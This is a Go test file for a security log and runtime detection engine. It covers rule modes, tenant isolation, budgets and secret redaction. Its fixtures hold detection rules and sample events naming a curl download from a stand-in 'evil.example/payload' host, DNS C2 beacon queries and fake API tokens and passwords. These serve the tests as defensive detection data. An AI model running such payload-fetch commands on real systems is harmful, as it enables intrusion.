package detection

import (
	"context"
	"fmt"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/lilfrogdev/vulnfrog/internal/models"
)

func TestLiveEngineYAMLModesAndValidation(t *testing.T) {
	t.Parallel()
	eng := NewLiveEngine(LiveEngineOptions{MaxRulesPerWorkspace: 8})

	rawYAML := `rules:
  - id: dns-c2-active
    title: Suspicious DNS C2 Query
    description: Detects high-entropy DNS tunneling queries
    severity: high
    category: dns
    source: logs
    mitre_attack: ["T1071.004"]
    condition:
      all:
        - field: source
          op: eq
          value: dns
        - field: fields.dns_looks_base32_or_hex
          op: eq
          value: "true"
  - id: dns-shadow-probe
    title: Shadow DNS Probe
    severity: medium
    source: logs
    condition:
      all:
        - field: source
          op: eq
          value: dns
        - field: fields.dns_tld
          op: eq
          value: xyz
  - id: dns-disabled
    title: Disabled DNS Rule
    severity: critical
    source: logs
    enabled: false
    condition:
      field: source
      op: eq
      value: dns
`
	shadowIDs := map[string]struct{}{"dns-shadow-probe": {}}
	if err := eng.SetWorkspaceYAML("ws_a", []byte(rawYAML), shadowIDs); err != nil {
		t.Fatalf("SetWorkspaceYAML failed: %v", err)
	}
	// Mutating caller map after registration must not affect compiled rules.
	delete(shadowIDs, "dns-shadow-probe")
	shadowIDs["dns-c2-active"] = struct{}{}

	if got := eng.WorkspaceRuleCount("ws_a"); got != 3 {
		t.Fatalf("WorkspaceRuleCount(ws_a) = %d, want 3", got)
	}

	// Failed YAML reload must preserve existing workspace rules atomically.
	if err := eng.SetWorkspaceYAML("ws_a", []byte("id: broken\nunknown_key: 1\n"), nil); err == nil {
		t.Fatal("expected error for invalid YAML")
	}
	if got := eng.WorkspaceRuleCount("ws_a"); got != 3 {
		t.Fatalf("WorkspaceRuleCount after failed reload = %d, want 3", got)
	}
	if err := eng.SetWorkspaceYAML("", []byte(rawYAML), nil); err == nil {
		t.Fatal("expected error for empty workspace id")
	}
	if err := eng.SetWorkspaceConfig("ws_bad_mode", WorkspaceRuleConfig{
		Rules:       []Rule{baseRule()},
		DefaultMode: RuleMode("invalid"),
	}); err == nil {
		t.Fatal("expected error for invalid rule mode")
	}

	// Exceeding MaxRulesPerWorkspace must fail closed.
	tooMany := make([]Rule, 9)
	for i := range tooMany {
		r := baseRule()
		r.ID = fmt.Sprintf("rule_%d", i)
		tooMany[i] = r
	}
	if err := eng.SetWorkspaceRules("ws_cap", tooMany, nil); err == nil {
		t.Fatal("expected error exceeding MaxRulesPerWorkspace")
	}

	now := time.Date(2026, 5, 1, 12, 0, 0, 0, time.UTC)
	events := []models.SecurityLogEvent{
		{
			ID:        "log_1",
			Timestamp: now,
			Source:    "dns",
			Category:  "dns",
			Message:   "DNS query a1b2c3d4e5f6.evil.xyz",
			Fields: map[string]string{
				"dns_qname":               "a1b2c3d4e5f6.evil.xyz",
				"dns_tld":                 "xyz",
				"dns_looks_base32_or_hex": "true",
			},
		},
	}

	res := eng.EvaluateLogBatch(t.Context(), "ws_a", events)
	if res.Truncated || res.EvaluatedEvents != 1 {
		t.Fatalf("unexpected batch result metadata: %+v", res)
	}
	if len(res.Matches) != 1 {
		t.Fatalf("active matches = %d, want 1: %+v", len(res.Matches), res.Matches)
	}
	m := res.Matches[0]
	if m.RuleID != "dns-c2-active" || m.RuleMatch.RuleID != "dns-c2-active" || m.Mode != RuleModeActive {
		t.Fatalf("unexpected active match: %+v", m)
	}
	if m.EventID != "log_1" || m.EventIndex != 0 || !m.Timestamp.Equal(now) {
		t.Fatalf("unexpected event metadata: %+v", m)
	}
	if len(m.MITREAttack) != 1 || m.MITREAttack[0] != "T1071.004" {
		t.Fatalf("unexpected mitre tags: %+v", m.MITREAttack)
	}

	if len(res.ShadowMatches) != 1 {
		t.Fatalf("shadow matches = %d, want 1: %+v", len(res.ShadowMatches), res.ShadowMatches)
	}
	if res.ShadowMatches[0].RuleID != "dns-shadow-probe" || res.ShadowMatches[0].Mode != RuleModeShadow {
		t.Fatalf("unexpected shadow match: %+v", res.ShadowMatches[0])
	}

	// Workspace-wide shadow ruleset mode turns all enabled rules into shadow-only matches.
	rules, err := ParseRulesYAML([]byte(rawYAML))
	if err != nil {
		t.Fatalf("ParseRulesYAML: %v", err)
	}
	if err := eng.SetWorkspaceConfig("ws_shadow_all", WorkspaceRuleConfig{
		Rules:       rules,
		DefaultMode: RuleModeShadow,
	}); err != nil {
		t.Fatalf("SetWorkspaceConfig shadow mode: %v", err)
	}
	shadowRes := eng.EvaluateLogBatch(t.Context(), "ws_shadow_all", events)
	if len(shadowRes.Matches) != 0 {
		t.Fatalf("shadow ruleset emitted active matches: %+v", shadowRes.Matches)
	}
	if len(shadowRes.ShadowMatches) != 2 {
		t.Fatalf("shadow ruleset shadow matches = %d, want 2 (disabled excluded): %+v", len(shadowRes.ShadowMatches), shadowRes.ShadowMatches)
	}
}

func TestLiveEngineTenantIsolationAndEviction(t *testing.T) {
	t.Parallel()
	eng := NewLiveEngine(LiveEngineOptions{MaxWorkspaces: 2})

	ruleA := Rule{
		ID: "ws-a-rule", Title: "WS A Rule", Severity: models.SeverityHigh, Source: SourceLogs,
		Condition: Condition{Field: "category", Op: OpEq, Value: "suricata_alert"},
	}
	ruleB := Rule{
		ID: "ws-b-rule", Title: "WS B Rule", Severity: models.SeverityMedium, Source: SourceLogs,
		Condition: Condition{Field: "category", Op: OpEq, Value: "firewall_block"},
	}
	ruleC := Rule{
		ID: "ws-c-rule", Title: "WS C Rule", Severity: models.SeverityLow, Source: SourceLogs,
		Condition: Condition{Field: "source", Op: OpEq, Value: "auth"},
	}

	if err := eng.SetWorkspaceRules("ws_a", []Rule{ruleA}, nil); err != nil {
		t.Fatalf("set ws_a: %v", err)
	}
	if err := eng.SetWorkspaceRules("ws_b", []Rule{ruleB}, nil); err != nil {
		t.Fatalf("set ws_b: %v", err)
	}

	suricataEvt := []models.SecurityLogEvent{{ID: "e1", Source: "suricata", Category: "suricata_alert", Message: "ET MALWARE"}}
	if res := eng.EvaluateLogBatch(t.Context(), "ws_b", suricataEvt); len(res.Matches) != 0 {
		t.Fatalf("ws_a rule leaked into ws_b: %+v", res.Matches)
	}
	if res := eng.EvaluateLogBatch(t.Context(), "ws_unknown", suricataEvt); len(res.Matches) != 0 || res.EvaluatedEvents != 0 {
		t.Fatalf("unexpected match on unconfigured workspace: %+v", res)
	}
	// Evaluate ws_a so ws_b becomes least-recently-used.
	if res := eng.EvaluateLogBatch(t.Context(), "ws_a", suricataEvt); len(res.Matches) != 1 || res.Matches[0].RuleID != "ws-a-rule" {
		t.Fatalf("ws_a did not match expected rule: %+v", res)
	}

	// Updating existing workspace ws_a must not evict ws_b.
	if err := eng.SetWorkspaceRules("ws_a", []Rule{ruleA}, nil); err != nil {
		t.Fatalf("update ws_a: %v", err)
	}
	if eng.WorkspaceRuleCount("ws_b") != 1 {
		t.Fatal("updating existing workspace unexpectedly evicted ws_b")
	}

	// Inserting ws_c at capacity must evict LRU workspace (ws_b).
	if err := eng.SetWorkspaceRules("ws_c", []Rule{ruleC}, nil); err != nil {
		t.Fatalf("set ws_c: %v", err)
	}
	if eng.WorkspaceRuleCount("ws_b") != 0 {
		t.Fatalf("expected ws_b to be evicted, count=%d", eng.WorkspaceRuleCount("ws_b"))
	}
	if eng.WorkspaceRuleCount("ws_a") != 1 || eng.WorkspaceRuleCount("ws_c") != 1 {
		t.Fatalf("unexpected counts after eviction: ws_a=%d ws_c=%d", eng.WorkspaceRuleCount("ws_a"), eng.WorkspaceRuleCount("ws_c"))
	}

	eng.ClearWorkspace("ws_a")
	if eng.WorkspaceRuleCount("ws_a") != 0 {
		t.Fatalf("ClearWorkspace did not remove ws_a")
	}
	if res := eng.EvaluateLogBatch(t.Context(), "ws_a", suricataEvt); len(res.Matches) != 0 {
		t.Fatalf("cleared workspace still matched: %+v", res)
	}
}

func TestLiveEngineEnrichedLogsRuntimeAndAuditExclusion(t *testing.T) {
	t.Parallel()
	eng := NewLiveEngine(LiveEngineOptions{})

	rawYAML := `rules:
  - id: suricata-c2
    title: Suricata C2 Alert
    severity: critical
    source: logs
    mitre_attack: ["T1071.001"]
    condition:
      all:
        - field: source
          op: eq
          value: suricata
        - field: fields.alert.signature_id
          op: eq
          value: "2031234"
  - id: dns-c2
    title: DNS High Entropy Domain
    severity: high
    source: logs
    condition:
      all:
        - field: source
          op: eq
          value: dns
        - field: fields.dns_qname
          op: endswith
          value: ".c2.example"
  - id: catch-all-logs
    title: Catch All Logs
    severity: info
    source: logs
    condition:
      field: message
      op: exists
      value: true
  - id: runtime-curl-pipe
    title: Runtime Curl Exec
    severity: high
    source: runtime
    mitre_attack: ["T1059"]
    condition:
      all:
        - field: comm
          op: eq
          value: curl
        - field: args
          op: contains
          value: "evil.example/payload"
  - id: runtime-pod-match
    title: Runtime Pod Namespace Match
    severity: medium
    source: runtime
    condition:
      all:
        - field: fields.pod_namespace
          op: eq
          value: prod-payments
        - field: uid
          op: eq
          value: 0
`
	if err := eng.SetWorkspaceYAML("ws_1", []byte(rawYAML), nil); err != nil {
		t.Fatalf("SetWorkspaceYAML: %v", err)
	}

	logEvents := []models.SecurityLogEvent{
		{ID: "aud_1", Source: "audit", Message: "audit event must never match"},
		{ID: "aud_2", Source: " AUDIT ", Message: "uppercase audit must never match"},
		{ID: "aud_3", Source: "au\x00dit", Message: "null-padded audit must never match"},
		{
			ID:       "sur_1",
			Source:   "suricata",
			Category: "suricata_alert",
			Message:  "ET MALWARE Helian C2 Activity Authorization: Bearer eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjMifQ.signature123",
			Fields: map[string]string{
				"alert.signature_id": "2031234",
				"alert.signature":    "ET MALWARE Helian C2 Activity",
			},
		},
		{
			ID:       "dns_1",
			Source:   "dns",
			Category: "dns",
			Message:  "query beacon.c2.example API_KEY=sk-secret9988776655",
			Fields: map[string]string{
				"dns_qname": "beacon.c2.example",
				"dns_tld":   "example",
			},
		},
		{
			ID:       "rt_as_log_runtime",
			Source:   "runtime",
			Category: "exec",
			Process:  "curl",
			Message:  "exec curl",
			Fields: map[string]string{
				"comm": "curl",
				"args": "curl https://evil.example/payload --token ghp_1234567890abcdef",
			},
		},
		{
			ID:       "rt_as_log_ebpf",
			Source:   "ebpf",
			Category: "exec",
			Process:  "curl",
			Message:  "exec curl",
			Fields: map[string]string{
				"comm": "curl",
				"args": "curl https://evil.example/payload",
			},
		},
	}

	logRes := eng.EvaluateLogBatch(t.Context(), "ws_1", logEvents)
	// Audit events (3) must be skipped completely.
	if logRes.EvaluatedEvents != 4 {
		t.Fatalf("EvaluatedEvents = %d, want 4 (3 audit skipped)", logRes.EvaluatedEvents)
	}
	byEvent := map[string][]string{}
	for _, m := range logRes.Matches {
		byEvent[m.EventID] = append(byEvent[m.EventID], m.RuleID)
		for _, secret := range []string{"eyJhbGciOiJIUzI1NiJ9", "sk-secret9988776655", "ghp_1234567890abcdef"} {
			if strings.Contains(m.RedactedSummary, secret) {
				t.Fatalf("secret %q leaked into RedactedSummary: %q", secret, m.RedactedSummary)
			}
		}
	}
	for _, audID := range []string{"aud_1", "aud_2", "aud_3"} {
		if len(byEvent[audID]) != 0 {
			t.Fatalf("audit event %s matched rules: %v", audID, byEvent[audID])
		}
	}
	if !containsStr(byEvent["sur_1"], "suricata-c2") {
		t.Fatalf("suricata event did not match suricata-c2: %v", byEvent["sur_1"])
	}
	if !containsStr(byEvent["dns_1"], "dns-c2") {
		t.Fatalf("dns event did not match dns-c2: %v", byEvent["dns_1"])
	}
	if !containsStr(byEvent["rt_as_log_runtime"], "runtime-curl-pipe") || containsStr(byEvent["rt_as_log_runtime"], "catch-all-logs") {
		t.Fatalf("runtime-sourced log event matched wrong rules: %v", byEvent["rt_as_log_runtime"])
	}
	if !containsStr(byEvent["rt_as_log_ebpf"], "runtime-curl-pipe") || containsStr(byEvent["rt_as_log_ebpf"], "catch-all-logs") {
		t.Fatalf("ebpf-sourced log event matched wrong rules: %v", byEvent["rt_as_log_ebpf"])
	}

	// EvaluateRuntimeBatch directly on models.RuntimeEvent.
	rtEvents := []models.RuntimeEvent{
		{
			ID:           "rte_1",
			Kind:         models.RuntimeKindExec,
			PID:          101,
			UID:          0,
			Comm:         "curl",
			Args:         "curl https://user:superpass@evil.example/payload",
			PodName:      "pay-api-1",
			PodNamespace: "prod-payments",
		},
	}
	rtRes := eng.EvaluateRuntimeBatch(t.Context(), "ws_1", rtEvents)
	if rtRes.EvaluatedEvents != 1 || len(rtRes.Matches) != 2 {
		t.Fatalf("unexpected runtime batch result: %+v", rtRes)
	}
	for _, m := range rtRes.Matches {
		if strings.Contains(m.RedactedSummary, "superpass") {
			t.Fatalf("password leaked into runtime RedactedSummary: %q", m.RedactedSummary)
		}
	}
}

func TestLiveEngineBudgetsTimeoutsAndCancellation(t *testing.T) {
	t.Parallel()

	t.Run("timeout_mock_clock", func(t *testing.T) {
		t.Parallel()
		base := time.Date(2026, 5, 1, 0, 0, 0, 0, time.UTC)
		calls := 0
		eng := NewLiveEngine(LiveEngineOptions{
			MaxBatchDuration: 50 * time.Millisecond,
			Now: func() time.Time {
				calls++
				if calls <= 3 {
					return base.Add(time.Duration(calls-1) * 10 * time.Millisecond)
				}
				return base.Add(100 * time.Millisecond)
			},
		})
		if err := eng.SetWorkspaceRules("ws_1", []Rule{baseRule()}, nil); err != nil {
			t.Fatalf("set rules: %v", err)
		}
		events := make([]models.SecurityLogEvent, 10)
		for i := range events {
			events[i] = models.SecurityLogEvent{ID: fmt.Sprintf("e%d", i), Source: "auth", Actor: "root"}
		}
		res := eng.EvaluateLogBatch(t.Context(), "ws_1", events)
		if !res.Truncated || res.TruncatedReason != "timeout" {
			t.Fatalf("got truncated=%v reason=%q, want timeout", res.Truncated, res.TruncatedReason)
		}
		if res.EvaluatedEvents == 0 || res.EvaluatedEvents >= len(events) {
			t.Fatalf("expected partial evaluation on timeout, got EvaluatedEvents=%d", res.EvaluatedEvents)
		}
	})

	t.Run("context_canceled_and_deadline", func(t *testing.T) {
		t.Parallel()
		eng := NewLiveEngine(LiveEngineOptions{})
		if err := eng.SetWorkspaceRules("ws_1", []Rule{baseRule()}, nil); err != nil {
			t.Fatalf("set rules: %v", err)
		}
		events := []models.SecurityLogEvent{{ID: "e0", Source: "auth", Actor: "root"}}

		canceledCtx, cancel := context.WithCancel(t.Context())
		cancel()
		res := eng.EvaluateLogBatch(canceledCtx, "ws_1", events)
		if !res.Truncated || res.TruncatedReason != "context_canceled" || res.EvaluatedEvents != 0 {
			t.Fatalf("unexpected canceled result: %+v", res)
		}

		expiredCtx, cancelDeadline := context.WithDeadline(t.Context(), time.Now().Add(-time.Second))
		defer cancelDeadline()
		res2 := eng.EvaluateLogBatch(expiredCtx, "ws_1", events)
		if !res2.Truncated || res2.TruncatedReason != "timeout" || res2.EvaluatedEvents != 0 {
			t.Fatalf("unexpected expired deadline result: %+v", res2)
		}
	})

	t.Run("match_budget_and_shadow_non_starvation", func(t *testing.T) {
		t.Parallel()
		eng := NewLiveEngine(LiveEngineOptions{
			MaxMatchesPerEvent: 2,
			MaxMatchesPerBatch: 3,
		})
		rules := []Rule{
			{ID: "r_act_1", Title: "A1", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "category", Op: OpEq, Value: "alert"}},
			{ID: "r_act_2", Title: "A2", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "category", Op: OpEq, Value: "alert"}},
			{ID: "r_act_3", Title: "A3", Severity: models.SeverityHigh, Source: SourceLogs, Condition: Condition{Field: "category", Op: OpEq, Value: "alert"}},
			{ID: "r_shadow", Title: "S1", Severity: models.SeverityLow, Source: SourceLogs, Condition: Condition{Field: "source", Op: OpEq, Value: "dns"}},
		}
		if err := eng.SetWorkspaceRules("ws_1", rules, map[string]struct{}{"r_shadow": {}}); err != nil {
			t.Fatalf("set rules: %v", err)
		}
		// 5 noisy shadow events precede 2 active events; shadow cap must not starve active detections.
		events := []models.SecurityLogEvent{
			{ID: "s0", Source: "dns", Category: "dns"},
			{ID: "s1", Source: "dns", Category: "dns"},
			{ID: "s2", Source: "dns", Category: "dns"},
			{ID: "s3", Source: "dns", Category: "dns"},
			{ID: "s4", Source: "dns", Category: "dns"},
			{ID: "a0", Source: "suricata", Category: "alert"},
			{ID: "a1", Source: "suricata", Category: "alert"},
		}
		res := eng.EvaluateLogBatch(t.Context(), "ws_1", events)
		if !res.Truncated || res.TruncatedReason != "match_budget" {
			t.Fatalf("expected match_budget truncation, got %+v", res)
		}
		if len(res.ShadowMatches) != 3 {
			t.Fatalf("shadow matches = %d, want capped at 3", len(res.ShadowMatches))
		}
		// a0 hits per-event cap (2), a1 hits per-batch cap (+1 = 3).
		if len(res.Matches) != 3 {
			t.Fatalf("active matches = %d, want 3 (not starved by shadow)", len(res.Matches))
		}
	})

	t.Run("work_budget_fails_closed_inside_not", func(t *testing.T) {
		t.Parallel()
		eng := NewLiveEngine(LiveEngineOptions{MaxEvalWorkStepsPerEvent: 1})
		rule := Rule{
			ID: "not-rule", Title: "Negated", Severity: models.SeverityHigh, Source: SourceLogs,
			Condition: Condition{
				Not: &Condition{Field: "actor", Op: OpEq, Value: "nobody"},
			},
		}
		if err := eng.SetWorkspaceRules("ws_1", []Rule{rule}, nil); err != nil {
			t.Fatalf("set rules: %v", err)
		}
		res := eng.EvaluateLogBatch(t.Context(), "ws_1", []models.SecurityLogEvent{{ID: "e0", Source: "auth", Actor: "root"}})
		if !res.Truncated || res.TruncatedReason != "work_budget" {
			t.Fatalf("expected work_budget truncation, got %+v", res)
		}
		if len(res.Matches) != 0 {
			t.Fatalf("NOT clause must fail closed on work budget exhaustion, got %+v", res.Matches)
		}
	})
}

func TestLiveEngineConcurrentRaceSafety(t *testing.T) {
	t.Parallel()
	eng := NewLiveEngine(LiveEngineOptions{MaxWorkspaces: 16})

	yamlA := []byte(`rules:
  - id: r-dns
    title: DNS
    severity: high
    source: logs
    condition:
      field: source
      op: eq
      value: dns
  - id: r-rt
    title: RT
    severity: high
    source: runtime
    condition:
      field: comm
      op: eq
      value: bash
`)
	yamlB := []byte(`rules:
  - id: r-suricata
    title: Suricata
    severity: critical
    source: logs
    condition:
      field: source
      op: eq
      value: suricata
`)

	start := make(chan struct{})
	var wg sync.WaitGroup
	for g := 0; g < 8; g++ {
		wg.Add(1)
		go func(worker int) {
			defer wg.Done()
			<-start
			ws := fmt.Sprintf("ws_%d", worker%4)
			for i := 0; i < 60; i++ {
				switch (worker + i) % 5 {
				case 0:
					_ = eng.SetWorkspaceYAML(ws, yamlA, nil)
				case 1:
					_ = eng.SetWorkspaceYAML(ws, yamlB, map[string]struct{}{"r-suricata": {}})
				case 2:
					_ = eng.WorkspaceRuleCount(ws)
				case 3:
					eng.EvaluateLogBatch(t.Context(), ws, []models.SecurityLogEvent{
						{ID: "l1", Source: "dns", Message: "q"},
						{ID: "l2", Source: "suricata", Message: "alert"},
					})
				case 4:
					if i%15 == 0 {
						eng.ClearWorkspace(ws)
					} else {
						eng.EvaluateRuntimeBatch(t.Context(), ws, []models.RuntimeEvent{
							{ID: "r1", Kind: models.RuntimeKindExec, Comm: "bash", PID: 10},
						})
					}
				}
			}
		}(g)
	}
	close(start)
	wg.Wait()
}

func BenchmarkLiveEngineEvaluateLogBatch(b *testing.B) {
	eng := NewLiveEngine(LiveEngineOptions{})
	rules := make([]Rule, 0, 32)
	for i := 0; i < 32; i++ {
		rules = append(rules, Rule{
			ID:       fmt.Sprintf("bench-rule-%02d", i),
			Title:    fmt.Sprintf("Bench Rule %02d", i),
			Severity: models.SeverityHigh,
			Source:   SourceLogs,
			Condition: Condition{
				All: []Condition{
					{Field: "source", Op: OpEq, Value: "dns"},
					{Field: "fields.dns_tld", Op: OpEq, Value: fmt.Sprintf("tld%02d", i)},
				},
			},
		})
	}
	if err := eng.SetWorkspaceRules("ws_bench", rules, nil); err != nil {
		b.Fatalf("SetWorkspaceRules: %v", err)
	}

	batch := make([]models.SecurityLogEvent, 200)
	now := time.Date(2026, 5, 1, 0, 0, 0, 0, time.UTC)
	for i := range batch {
		tld := "com"
		if i%50 == 0 {
			tld = "tld05"
		}
		batch[i] = models.SecurityLogEvent{
			ID:        fmt.Sprintf("ev_%d", i),
			Timestamp: now,
			Source:    "dns",
			Category:  "dns",
			Message:   "DNS query host." + tld,
			Fields: map[string]string{
				"dns_qname": "host." + tld,
				"dns_tld":   tld,
			},
		}
	}

	ctx := context.Background()
	b.ReportAllocs()
	b.ResetTimer()
	for i := 0; i < b.N; i++ {
		res := eng.EvaluateLogBatch(ctx, "ws_bench", batch)
		if len(res.Matches) != 4 {
			b.Fatalf("got %d matches, want 4", len(res.Matches))
		}
	}
}

func containsStr(list []string, target string) bool {
	for _, s := range list {
		if s == target {
			return true
		}
	}
	return false
}
